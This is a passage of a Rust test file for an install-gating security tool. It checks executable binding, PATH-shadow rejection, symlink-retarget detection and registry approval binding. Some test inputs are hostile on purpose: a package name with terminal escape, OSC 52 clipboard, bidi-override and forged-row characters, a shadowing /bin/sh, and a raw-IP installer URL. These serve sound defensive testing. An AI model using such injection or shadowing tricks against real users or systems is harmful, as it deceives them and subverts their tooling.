            .expect("unchanged executable identity must verify");

        std::fs::write(&canonical, b"#!/bin/sh\nexit 99\n").unwrap();
        std::fs::set_permissions(&canonical, std::fs::Permissions::from_mode(0o755)).unwrap();
        let error = binding
            .verify_program_with_denied(program, &[])
            .expect_err("replacement at the approved script path must fail");
        assert!(error.to_string().contains("changed"), "{error}");
    }

    #[test]
    #[cfg(unix)]
    fn normal_user_managed_manager_is_safely_bound() {
        use std::os::unix::fs::PermissionsExt as _;

        let global = crate::cli::test_harness::ENV_LOCK
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        let account_home = global
            .previous_env("HOME")
            .map(Path::new)
            .expect("test account HOME");
        let directory = tempfile::Builder::new()
            .prefix("tirith-user-install-manager-")
            .tempdir_in(account_home)
            .unwrap();
        let bin = directory.path().join("bin");
        std::fs::create_dir(&bin).unwrap();
        let manager = bin.join("cargo");
        std::fs::write(&manager, b"#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&manager, std::fs::Permissions::from_mode(0o755)).unwrap();

        let user_path = std::env::join_paths([bin.as_path()]).expect("test PATH is representable");
        let binding = InstallExecutableBinding::resolve_on_path("cargo", &user_path)
            .expect("a validated user-managed package manager must be supported");
        assert_eq!(binding.path(), manager);
        binding
            .verify_program_with_denied(manager.to_str().unwrap(), &[])
            .expect("the safely bound user manager must revalidate");
        #[cfg(target_os = "linux")]
        assert!(
            binding.trusted.bound_launch_fd().is_none(),
            "a user-managed shebang entrypoint must retain pathname semantics"
        );
    }

    #[test]
    #[cfg(unix)]
    fn writable_path_shadow_of_system_executable_is_rejected() {
        use std::os::unix::fs::PermissionsExt as _;

        let global = crate::cli::test_harness::ENV_LOCK
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        let account_home = global
            .previous_env("HOME")
            .map(Path::new)
            .expect("test account HOME");
        let directory = tempfile::Builder::new()
            .prefix("tirith-install-manager-shadow-")
            .tempdir_in(account_home)
            .unwrap();
        let bin = directory.path().join("bin");
        std::fs::create_dir(&bin).unwrap();
        let manager = bin.join("sh");
        std::fs::write(&manager, b"#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&manager, std::fs::Permissions::from_mode(0o755)).unwrap();

        let before_system = std::env::join_paths([bin.as_path(), Path::new("/bin")])
            .expect("test PATH is representable");
        let error = InstallExecutableBinding::resolve_on_path("sh", &before_system)
            .expect_err("a writable first hit that shadows /bin/sh must be rejected");
        assert_eq!(error.kind(), std::io::ErrorKind::PermissionDenied);
        assert!(error
            .to_string()
            .contains("shadows later trusted system executable /bin/sh"));
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn shebang_manager_can_load_sibling_relative_resources() {
        use std::os::unix::fs::PermissionsExt as _;

        let global = crate::cli::test_harness::ENV_LOCK
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        let account_home = global
            .previous_env("HOME")
            .map(Path::new)
            .expect("test account HOME");
        let directory = tempfile::Builder::new()
            .prefix("tirith-shebang-manager-")
            .tempdir_in(account_home)
            .unwrap();
        let bin = directory.path().join("bin");
        let lib = directory.path().join("lib");
        std::fs::create_dir(&bin).unwrap();
        std::fs::create_dir(&lib).unwrap();
        std::fs::write(lib.join("value.txt"), b"sibling-resource\n").unwrap();
        let manager = bin.join("manager");
        std::fs::write(
            &manager,
            b"#!/bin/sh\nscript_dir=${0%/*}\nIFS= read -r value < \"$script_dir/../lib/value.txt\"\nprintf '%s' \"$value\"\n",
        )
        .unwrap();
        std::fs::set_permissions(&manager, std::fs::Permissions::from_mode(0o755)).unwrap();

        let trusted =
            tirith_core::trusted_child::TrustedExecutable::from_absolute(&manager, &[]).unwrap();
        let binding = InstallExecutableBinding::from_trusted(trusted).unwrap();
        assert!(binding.trusted.bound_launch_fd().is_none());
        let source_binding = InstallSourceBinding::capture(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo".to_string()],
        )
        .unwrap();
        let argv = InstallArgv {
            program: manager.display().to_string(),
            args: Vec::new(),
        };
        let runner = ProcessInstallRunner {
            executable: &binding,
            source_binding: &source_binding,
            execution: std::cell::RefCell::new(Some(prepared_execution_for_bound_executable(
                &argv,
                &Policy::default(),
                &binding,
            ))),
            execution_permit: std::cell::RefCell::new(None),
        };
        runner
            .authorize_before_checkpoint(manager.to_str().unwrap(), &[])
            .unwrap();
        let output = runner.run(manager.to_str().unwrap(), &[], true).unwrap();

        assert_eq!(output.exit_code, Some(0));
        assert_eq!(output.stdout.as_deref(), Some("sibling-resource"));
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn executable_binding_preserves_multicall_invocation_without_following_retargeting() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use std::os::unix::fs::{symlink, PermissionsExt as _};

        let directory = tempfile::Builder::new()
            .prefix("tirith-install-multicall-")
            .tempdir_in(trusted_account_home().expect("OS account home"))
            .unwrap();
        let rustup = PathBuf::from("/bin/sh").canonicalize().unwrap();
        let cargo = directory.path().join("cargo");
        symlink(&rustup, &cargo).unwrap();

        let trusted =
            tirith_core::trusted_child::TrustedExecutable::from_absolute(&cargo, &[]).unwrap();
        let canonical = rustup.canonicalize().unwrap();
        let binding = InstallExecutableBinding::from_trusted_for_test(trusted).unwrap();
        assert_eq!(binding.path(), cargo);
        assert_eq!(binding.canonical_path, canonical);
        binding
            .verify_program_with_denied(cargo.to_str().unwrap(), &[])
            .expect("the unchanged selected proxy and target must verify");

        let source_binding = InstallSourceBinding::capture(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo".to_string()],
        )
        .unwrap();
        let args = vec!["-c".to_string(), "printf '%s' \"${0##*/}\"".to_string()];
        let argv = InstallArgv {
            program: cargo.display().to_string(),
            args: args.clone(),
        };
        let runner = ProcessInstallRunner {
            executable: &binding,
            source_binding: &source_binding,
            execution: std::cell::RefCell::new(Some(prepared_execution_for_bound_executable(
                &argv,
                &Policy::default(),
                &binding,
            ))),
            execution_permit: std::cell::RefCell::new(None),
        };
        runner
            .authorize_before_checkpoint(cargo.to_str().unwrap(), &args)
            .unwrap();
        let output = runner.run(cargo.to_str().unwrap(), &args, true).unwrap();
        assert_eq!(output.exit_code, Some(0));
        assert_eq!(output.stdout.as_deref(), Some("cargo"));

        let replacement = directory.path().join("replacement");
        std::fs::write(&replacement, b"#!/bin/sh\nprintf replacement\n").unwrap();
        std::fs::set_permissions(&replacement, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::remove_file(&cargo).unwrap();
        symlink(&replacement, &cargo).unwrap();
        binding
            .verify_program_with_denied(cargo.to_str().unwrap(), &[])
            .expect("retargeting argv[0] metadata cannot change the retained launch identity");
        // The first spawn consumed its one-shot permit. Re-authorize the same
        // immutable executable binding for this second invocation; the path
        // retarget must still be unable to change what the retained fd runs.
        let retargeted_runner = ProcessInstallRunner {
            executable: &binding,
            source_binding: &source_binding,
            execution: std::cell::RefCell::new(Some(prepared_execution_for_bound_executable(
                &argv,
                &Policy::default(),
                &binding,
            ))),
            execution_permit: std::cell::RefCell::new(None),
        };
        retargeted_runner
            .authorize_before_checkpoint(cargo.to_str().unwrap(), &args)
            .unwrap();
        let output = retargeted_runner
            .run(cargo.to_str().unwrap(), &args, true)
            .unwrap();
        assert_eq!(output.exit_code, Some(0));
        assert_eq!(output.stdout.as_deref(), Some("cargo"));
    }

    #[test]
    #[cfg(unix)]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn executable_binding_rejects_unsealed_script_proxy_retargeting() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use std::os::unix::fs::{symlink, PermissionsExt as _};

        let directory = tempfile::Builder::new()
            .prefix("tirith-install-script-proxy-")
            .tempdir_in(trusted_account_home().expect("OS account home"))
            .unwrap();
        let original = directory.path().join("original");
        let replacement = directory.path().join("replacement");
        for path in [&original, &replacement] {
            std::fs::write(path, b"#!/bin/sh\nexit 0\n").unwrap();
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let cargo = directory.path().join("cargo");
        symlink(&original, &cargo).unwrap();

        let trusted =
            tirith_core::trusted_child::TrustedExecutable::from_absolute(&cargo, &[]).unwrap();
        let binding = InstallExecutableBinding::from_trusted_for_test(trusted).unwrap();
        binding
            .verify_program_with_denied(cargo.to_str().unwrap(), &[])
            .expect("the unchanged script proxy and target must verify");

        std::fs::remove_file(&cargo).unwrap();
        symlink(&replacement, &cargo).unwrap();
        let error = binding
            .verify_program_with_denied(cargo.to_str().unwrap(), &[])
            .expect_err("an unsealed script proxy retarget must fail closed");
        assert!(error.to_string().contains("different path"), "{error}");
    }

    #[test]
    fn install_human_display_strips_osc_bidi_controls_and_row_injection() {
        let hostile_name = concat!(
            "pkgSTART",
            "\x1b[31m",
            "\x1b]52;c;aGVsbG8=\x07",
            "\u{202e}",
            "\u{200b}",
            "\x08",
            "\rFORGED\n",
            "ENDvis",
        );
        let argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), hostile_name.to_string()],
        };
        let raw = argv.display();
        assert!(raw.contains('\x1b'));
        assert!(raw.contains('\u{202e}'));
        assert!(raw.contains('\n'));
        assert_eq!(argv.args[1], hostile_name, "structured argv stays lossless");

        for rendered in [
            install_command_for_human(&argv),
            install_value_for_human(hostile_name),
        ] {
            for forbidden in ['\x1b', '\x07', '\x08', '\r', '\n', '\u{202e}', '\u{200b}'] {
                assert!(
                    !rendered.contains(forbidden),
                    "U+{:04X} survived in {rendered:?}",
                    forbidden as u32,
                );
            }
            assert!(rendered.contains("pkgSTART"));
            assert!(rendered.contains("ENDvis"));
            assert_eq!(rendered.lines().count(), 1);
        }
    }

    #[test]
    fn decide_proceed_allow_goes() {
        let policy = Policy::default();
        assert!(matches!(
            decide_proceed(&allow_verdict(), &policy, false, false, true),
            ProceedDecision::Go
        ));
    }

    #[test]
    fn decide_proceed_block_stops_with_exit_1() {
        let policy = Policy::default();
        assert!(matches!(
            decide_proceed(&block_verdict(), &policy, true, false, true),
            ProceedDecision::Stop(1)
        ));
    }

    #[test]
    fn decide_proceed_warn_noninteractive_stops_without_yes() {
        let policy = Policy::default();
        assert!(matches!(
            decide_proceed(&warn_verdict(), &policy, false, false, true),
            ProceedDecision::Stop(2)
        ));
    }

    #[test]
    fn decide_proceed_warn_with_yes_goes() {
        let policy = Policy::default();
        assert!(matches!(
            decide_proceed(&warn_verdict(), &policy, false, true, true),
            ProceedDecision::Go
        ));
    }

    #[test]
    fn registry_authorization_is_only_needed_for_effective_online_resolution() {
        assert!(package_registry_transition_required(true, None));
        assert!(!package_registry_transition_required(false, None));
        assert!(!package_registry_transition_required(
            true,
            Some("custom registry")
        ));
    }

    #[test]
    fn unpinned_online_plan_uses_one_authorized_name_only_transaction() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let client = CountingRegistryClient {
            calls: std::cell::Cell::new(0),
        };
        let policy = Policy::default();
        let args = vec!["my-pkg".to_string()];
        let argv = install_txn::build_argv(PackageManager::Npm, &args);
        let session = AuthorizedRegistryResolver::new(&client, &policy, &argv);
        let exact = |eco: Ecosystem, name: &str, version: &str| session.resolve(eco, name, version);
        let name_only = |eco: Ecosystem, name: &str| session.resolve_name(eco, name);
        let request = PlanRequest {
            manager: PackageManager::Npm,
            user_args: &args,
            db: None,
            policy: &policy,
            cwd: None,
            interactive: false,
            online: OnlineMode::Resolver {
                exact: &exact,
                name_only: &name_only,
            },
        };

        let _plan = install_txn::plan_install(&request);

        assert_eq!(session.authorization_attempts.get(), 1);
        assert_eq!(client.calls.get(), 1);
        assert!(session.refusal.borrow().is_none());
    }

    struct CountingRegistryClient {
        calls: std::cell::Cell<usize>,
    }

    impl tirith_core::registry_api::RegistryClient for CountingRegistryClient {
        fn fetch(
            &self,
            _ecosystem: Ecosystem,
            name: &str,
        ) -> Result<
            tirith_core::registry_api::RegistryMetadata,
            tirith_core::registry_api::FetchError,
        > {
            self.calls.set(self.calls.get().saturating_add(1));
            Ok(tirith_core::registry_api::RegistryMetadata {
                source: "npm".to_string(),
                package_name: Some(name.to_string()),
                latest_version: Some("1.0.0".to_string()),
                ..Default::default()
            })
        }

        fn fetch_exact(
            &self,
            _ecosystem: Ecosystem,
            name: &str,
            version: &str,
        ) -> Result<
            tirith_core::registry_api::RegistryMetadata,
            tirith_core::registry_api::FetchError,
        > {
            self.calls.set(self.calls.get().saturating_add(1));
            Ok(tirith_core::registry_api::RegistryMetadata {
                source: "npm".to_string(),
                package_name: Some(name.to_string()),
                latest_version: Some(version.to_string()),
                selected_version: Some(version.to_string()),
                ..Default::default()
            })
        }
    }

    #[test]
    fn registry_session_rejects_changed_exact_request_before_client_fetch() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let client = CountingRegistryClient {
            calls: std::cell::Cell::new(0),
        };
        let argv = InstallArgv {
            program: "npm".to_string(),
            args: vec![
                "install".to_string(),
                "demo@1.0.0".to_string(),
                "other@2.0.0".to_string(),
            ],
        };
        let binding =
            InstallBoundaryBinding::from_registry_request(&argv, Ecosystem::Npm, "demo", "1.0.0");
        let operation = binding.operation();
        let permit = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerNetworkBoundary,
        >(&binding, &Policy::default())
        .unwrap()
        .consume_default_for_operation(&operation, Timestamp::now())
        .unwrap();
        let session = AuthorizedRegistrySession {
            client: &client,
            binding,
            request: RegistryRequestIdentity::exact(Ecosystem::Npm, "demo", "1.0.0"),
            permit,
        };

        assert!(matches!(
            session.gather_api_signals_exact(Ecosystem::Npm, "demo", "2.0.0"),
            Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch)
        ));
        assert_eq!(client.calls.get(), 0);
    }

    #[test]
    fn registry_name_session_rejects_changed_name_before_client_fetch() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let client = CountingRegistryClient {
            calls: std::cell::Cell::new(0),
        };
        let argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), "demo".to_string()],
        };
        let binding =
            InstallBoundaryBinding::from_registry_name_request(&argv, Ecosystem::Npm, "demo");
        let operation = binding.operation();
        let permit = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerNetworkBoundary,
        >(&binding, &Policy::default())
        .unwrap()
        .consume_default_for_operation(&operation, Timestamp::now())
        .unwrap();
        let session = AuthorizedRegistrySession {
            client: &client,
            binding,
            request: RegistryRequestIdentity::name_only(Ecosystem::Npm, "demo"),
            permit,
        };

        assert!(matches!(
            session.gather_name_existence(Ecosystem::Npm, "replacement"),
            Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch)
        ));
        assert_eq!(client.calls.get(), 0);
    }

    #[test]
    fn authorized_name_only_registry_lookup_does_not_write_history() {
        let _lock = crate::cli::test_harness::ENV_LOCK
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        let state = tempfile::tempdir().unwrap();
        let _state_guard = crate::cli::test_harness::EnvGuard::set("XDG_STATE_HOME", state.path());
        let client = CountingRegistryClient {
            calls: std::cell::Cell::new(0),
        };
        let argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), "demo".to_string()],
        };
        let policy = Policy::default();
        let resolver = AuthorizedRegistryResolver::new(&client, &policy, &argv);

        assert_eq!(
            resolver.resolve_name(Ecosystem::Npm, "demo"),
            tirith_core::package_risk::PackageExistence::Exists
        );
        assert_eq!(client.calls.get(), 1);
        assert!(resolver.refusal.borrow().is_none());
        assert!(
            !state.path().join("tirith/registry_snapshots").exists(),
            "a network-only authorization must not publish registry-history state"
        );
    }

    #[test]
    fn denied_name_only_registry_request_has_zero_client_effects() {
        let client = CountingRegistryClient {
            calls: std::cell::Cell::new(0),
        };
        let mut policy = Policy::default();
        policy.task_gate.mode = tirith_core::web3_policy::TaskGateMode::Enforce;
        policy
            .task_gate
            .effects_requiring_verified_provenance
            .insert(tirith_core::effects::CommandEffectKind::NetworkEgress);
        let argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), "demo".to_string()],
        };
        let resolver = AuthorizedRegistryResolver::new(&client, &policy, &argv);

        assert_eq!(
            resolver.resolve_name(Ecosystem::Npm, "demo"),
            tirith_core::package_risk::PackageExistence::Unknown
        );
        assert_eq!(client.calls.get(), 0);
        assert!(matches!(
            resolver.refusal.borrow().as_ref(),
            Some(tirith_core::task_boundary::BoundaryAuthorizationError::SchemaV2Required)
        ));
    }

    #[test]
    fn registry_authorization_binds_the_complete_package_set_and_exact_request() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let approved_argv = InstallArgv {
            program: "npm".to_string(),
            args: vec![
                "install".to_string(),
                "demo@1.0.0".to_string(),
                "other@2.0.0".to_string(),
            ],
        };
        let changed_argv = InstallArgv {
            program: "npm".to_string(),
            args: vec![
                "install".to_string(),
                "demo@1.0.0".to_string(),
                "replacement@2.0.0".to_string(),
            ],
        };
        let approved = InstallBoundaryBinding::from_registry_request(
            &approved_argv,
            Ecosystem::Npm,
            "demo",
            "1.0.0",
        );
        let changed_set = InstallBoundaryBinding::from_registry_request(
            &changed_argv,
            Ecosystem::Npm,
            "demo",
            "1.0.0",
        );
        let changed_request = InstallBoundaryBinding::from_registry_request(
            &approved_argv,
            Ecosystem::Npm,
            "demo",
            "2.0.0",
        );
        let name_only = InstallBoundaryBinding::from_registry_name_request(
            &approved_argv,
            Ecosystem::Npm,
            "demo",
        );
        let pending = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerNetworkBoundary,
        >(&approved, &Policy::default())
        .unwrap();

        assert!(pending.binds_operation(&approved.operation()));
        assert!(!pending.binds_operation(&changed_set.operation()));
        assert!(!pending.binds_operation(&changed_request.operation()));
        assert!(!pending.binds_operation(&name_only.operation()));
    }

    #[test]
    fn registry_session_consumes_exact_request_once_at_typed_adapter() {
        let client = CountingRegistryClient {
            calls: std::cell::Cell::new(0),
        };
        let argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), "demo@1.0.0".to_string()],
        };
        let policy = Policy::default();
        let resolver = AuthorizedRegistryResolver::new(&client, &policy, &argv);

        let signals = resolver.resolve(Ecosystem::Npm, "demo", "1.0.0");

        assert!(matches!(
            signals,
            tirith_core::package_risk::ApiSignals::Available { .. }
        ));
        assert_eq!(resolver.authorization_attempts.get(), 1);
        assert_eq!(client.calls.get(), 1);
        assert!(resolver.refusal.borrow().is_none());
    }

    #[test]
    fn operation_mismatch_is_rejected_before_replay_consumer_runs() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let policy = Policy::default();
        let approved_argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), "approved".to_string()],
        };
        let changed_argv = InstallArgv {
            program: "npm".to_string(),
            args: vec!["install".to_string(), "changed".to_string()],
        };
        let approved_binding = InstallBoundaryBinding::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerExecution,
            &approved_argv,
            PACKAGE_MANAGER_EXECUTION_EFFECTS,
        );
        let changed_binding = InstallBoundaryBinding::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerExecution,
            &changed_argv,
            PACKAGE_MANAGER_EXECUTION_EFFECTS,
        );
        let authorization = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerExecutionBoundary,
        >(&approved_binding, &policy)
        .unwrap();
        let consumer_calls = std::cell::Cell::new(0usize);

        let result = consume_exact_authorization(
            authorization,
            &changed_binding.operation(),
            |authorization| {
                consumer_calls.set(consumer_calls.get() + 1);
                authorization.consume_default(Timestamp::now())
            },
        );

        assert!(matches!(
            result,
            Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalMismatch)
        ));
        assert_eq!(
            consumer_calls.get(),
            0,
            "a binding mismatch must not reach replay consumption"
        );
    }

    #[test]
    fn package_manager_execution_approval_requires_the_real_cli_channel() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut policy = Policy::default();
        policy.task_gate.mode = tirith_core::web3_policy::TaskGateMode::Enforce;
        policy.task_gate.action_incomplete_analysis =
            tirith_core::web3_policy::Web3GuardAction::RequireApproval;
        let argv = InstallArgv {
            program: "ls".to_string(),
            args: vec!["-la".to_string()],
        };
        let binding = InstallBoundaryBinding::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerExecution,
            &argv,
            PACKAGE_MANAGER_EXECUTION_EFFECTS,
        );
        let pending = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerExecutionBoundary,
        >(&binding, &policy)
        .expect("incomplete execution should reach its typed approval channel");
        assert!(pending.requires_approval());

        let challenge = pending.package_manager_approval_challenge();
        assert!(matches!(
            challenge.confirm_cli(
                tirith_core::task_boundary::PackageManagerApprovalKind::Unattended,
                "",
            ),
            Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalRequired)
        ));
    }

    #[test]
    fn locally_derived_package_execution_fails_when_v2_provenance_is_required() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut policy = Policy::default();
        policy.task_gate.mode = tirith_core::web3_policy::TaskGateMode::Enforce;
        policy
            .task_gate
            .effects_requiring_verified_provenance
            .insert(tirith_core::effects::CommandEffectKind::PackageInstall);
        let argv = install_txn::build_argv(PackageManager::Npm, &["my-pkg".to_string()]);
        let binding = InstallBoundaryBinding::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerExecution,
            &argv,
            PACKAGE_MANAGER_EXECUTION_EFFECTS,
        );

        assert!(matches!(
            prepare_local_install_authorization::<
                tirith_core::task_boundary::PackageManagerExecutionBoundary,
            >(&binding, &policy),
            Err(tirith_core::task_boundary::BoundaryAuthorizationError::SchemaV2Required)
        ));
    }

    #[test]
    fn locally_derived_registry_access_fails_when_v2_provenance_is_required() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut policy = Policy::default();
        policy.task_gate.mode = tirith_core::web3_policy::TaskGateMode::Enforce;
        policy
            .task_gate
            .effects_requiring_verified_provenance
            .insert(tirith_core::effects::CommandEffectKind::NetworkEgress);
        let argv = install_txn::build_argv(PackageManager::Npm, &["my-pkg@1.0.0".to_string()]);
        let binding = InstallBoundaryBinding::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerNetwork,
            &argv,
            PACKAGE_MANAGER_NETWORK_EFFECTS,
        );

        assert!(matches!(
            prepare_local_install_authorization::<
                tirith_core::task_boundary::PackageManagerNetworkBoundary,
            >(&binding, &policy),
            Err(tirith_core::task_boundary::BoundaryAuthorizationError::SchemaV2Required)
        ));
    }

    #[test]
    fn fake_runner_records_argv_and_never_spawns() {
        let req_args = vec!["my-pkg".to_string()];
        let argv = install_txn::build_argv(PackageManager::Npm, &req_args);
        let plan = InstallPlan {
            manager: PackageManager::Npm,
            argv: argv.clone(),
            analysis_command: argv.display(),
            packages: vec![],
            verdict: allow_verdict(),
            notes: vec![],
            coverage: Default::default(),
        };
        let runner = FakeRunner::new(Some(0));
        let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(&[]);
        // cwd=None so no checkpoint (hermetic); json=true exercises the capture path.
        let code = run_and_record(&plan, None, true, false, &runner, &compiled);
        assert_eq!(code, 0);
        let seen = runner.seen.lock().unwrap();
        assert_eq!(seen.len(), 1, "the runner must be called exactly once");
        assert_eq!(seen[0].0, "npm");
        assert_eq!(seen[0].1, vec!["install", "my-pkg"]);
        assert!(
            seen[0].2,
            "JSON mode must request capture so child output is embedded"
        );
    }

    #[test]
    fn run_and_record_refuses_when_plan_changes_after_authorization() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let req_args = vec!["my-pkg".to_string()];
        let argv = install_txn::build_argv(PackageManager::Npm, &req_args);
        let mut plan = InstallPlan {
            manager: PackageManager::Npm,
            argv: argv.clone(),
            analysis_command: argv.display(),
            packages: vec![],
            verdict: allow_verdict(),
            notes: vec![],
            coverage: Default::default(),
        };
        let authorization = prepared_execution_for(&plan, &Policy::default());
        plan.argv.args.push("unexpected-package".to_string());
        let runner = FakeRunner::new(Some(0)).with_authorization(authorization);
        let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(&[]);

        let code = run_and_record(&plan, None, false, false, &runner, &compiled);

        assert_eq!(code, 1);
        assert!(
            runner.seen.lock().unwrap().is_empty(),
            "a changed operation must be refused before spawn"
        );
    }

    #[test]
    fn authorization_refusal_precedes_checkpoint_creation() {
        struct RefusingRunner;
        impl InstallRunner for RefusingRunner {
            fn authorize_before_checkpoint(
                &self,
                _program: &str,
                _args: &[String],
            ) -> std::io::Result<()> {
                Err(std::io::Error::other("test authorization refusal"))
            }

            fn run(
                &self,
                _program: &str,
                _args: &[String],
                _capture: bool,
            ) -> std::io::Result<InstallRunOutput> {
                panic!("authorization refusal reached the spawn seam")
            }
        }

        let _lock = crate::cli::test_harness::ENV_LOCK
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        let state = tempfile::tempdir().unwrap();
        let _state_guard = crate::cli::test_harness::EnvGuard::set("XDG_STATE_HOME", state.path());
        let cwd = tempfile::tempdir().unwrap();
        std::fs::write(cwd.path().join("tracked.txt"), b"before\n").unwrap();
        let argv = install_txn::build_argv(PackageManager::Npm, &["my-pkg".to_string()]);
        let plan = InstallPlan {
            manager: PackageManager::Npm,
            argv: argv.clone(),
            analysis_command: argv.display(),
            packages: vec![],
            verdict: allow_verdict(),
            notes: vec![],
            coverage: Default::default(),
        };
        let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(&[]);

        let code = run_and_record(
            &plan,
            cwd.path().to_str(),
            false,
            false,
            &RefusingRunner,
            &compiled,
        );

        assert_eq!(code, 1);
        assert!(
            !tirith_core::checkpoint::checkpoints_dir().exists(),
            "checkpoint state was written before execution authorization"
        );
    }

    #[test]
    fn fake_runner_propagates_nonzero_exit() {
        let req_args = vec!["my-pkg".to_string()];
        let argv = install_txn::build_argv(PackageManager::Cargo, &req_args);
        let plan = InstallPlan {
            manager: PackageManager::Cargo,
            argv: argv.clone(),
            analysis_command: argv.display(),
            packages: vec![],
            verdict: allow_verdict(),
            notes: vec![],
            coverage: Default::default(),
        };
        let runner = FakeRunner::new(Some(17));
        let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(&[]);
        let code = run_and_record(&plan, None, true, false, &runner, &compiled);
        assert_eq!(code, 17, "the install's own exit code must propagate");
    }

    #[test]
    fn fake_runner_signal_termination_is_failure() {
        let argv = install_txn::build_argv(PackageManager::Pip, &["x".to_string()]);
        let plan = InstallPlan {
            manager: PackageManager::Pip,
            argv: argv.clone(),
            analysis_command: argv.display(),
            packages: vec![],
            verdict: allow_verdict(),
            notes: vec![],
            coverage: Default::default(),
        };
        let runner = FakeRunner::new(None); // signal-terminated → no code
        let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(&[]);
        let code = run_and_record(&plan, None, true, false, &runner, &compiled);
        assert_eq!(code, 1);
    }

    #[test]
    fn json_mode_emits_single_parseable_envelope() {
        // PR #121 fix-list item 3 regression pin — JSON mode must request capture
        // so child output lands INSIDE the single envelope. We can't observe
        // stdout cleanly here, so we assert the runner is called with capture=true.
        let req_args = vec!["clean-pkg".to_string()];
        let argv = install_txn::build_argv(PackageManager::Pip, &req_args);
        let plan = InstallPlan {
            manager: PackageManager::Pip,
            argv: argv.clone(),
            analysis_command: argv.display(),
            packages: vec![],
            verdict: allow_verdict(),
            notes: vec![],
            coverage: Default::default(),
        };
        let runner = FakeRunner::new(Some(0))
            .with_capture("installing clean-pkg\nDone.\n", "warning: deprecated\n");
        let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(&[]);
        let _code = run_and_record(
            &plan, None, /* json = */ true, false, &runner, &compiled,
        );
        let seen = runner.seen.lock().unwrap();
        assert_eq!(seen.len(), 1);
        assert!(
            seen[0].2,
            "JSON mode must request capture; saw capture={}",
            seen[0].2,
        );
    }

    #[test]
    fn detect_manifest_flag_helper_is_internal() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // CLI-side smoke that the core's manifest detector fires through
        // `plan_install`; real coverage lives in `tirith-core::install_txn::tests`.
        let req = tirith_core::install_txn::PlanRequest {
            manager: PackageManager::Pip,
            user_args: &["-r".to_string(), "requirements.txt".to_string()],
            db: None,
            policy: &Policy::default(),
            cwd: None,
            interactive: false,
            online: tirith_core::install_txn::OnlineMode::Off,
        };
        let plan = tirith_core::install_txn::plan_install(&req);
        assert!(
            plan.verdict
                .findings
                .iter()
                .any(|f| f.title.contains("manifest install")),
            "the manifest-bypass finding must surface from the CLI's plan_install \
             call too: {:?}",
            plan.verdict.findings,
        );
    }

    #[test]
    fn preflight_url_plain_installer_does_not_block() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A plain https installer URL, analyzed as a download, must not block.
        let (verdict, _policy) =
            preflight_url("https://get.example-tool.sh/install.sh", None, false);
        assert_ne!(
            verdict.action,
            Action::Block,
            "a download-shaped preflight must not block a plain installer URL: {:?}",
            verdict.findings,
        );
    }

    #[test]
    fn preflight_url_raw_ip_is_flagged() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A raw-IP URL is suspicious; the preflight should surface it (raw_ip_url).
        let (verdict, _policy) = preflight_url("http://203.0.113.5/install.sh", None, false);
        assert!(
            verdict.action != Action::Allow,
            "a raw-IP install URL should raise at least one finding"
        );
    }

    #[test]
    fn shell_single_quote_escapes_metacharacters() {
        // CR10: a URL with shell metacharacters becomes one quoted token.
        assert_eq!(
            shell_single_quote("https://x.example/a?b=1&c=2"),
            "'https://x.example/a?b=1&c=2'"
        );
        // An embedded single quote is closed/escaped/reopened.
        assert_eq!(shell_single_quote("a'b"), "'a'\\''b'");
    }

    #[test]
    fn preflight_url_with_shell_metacharacters_no_spurious_findings() {
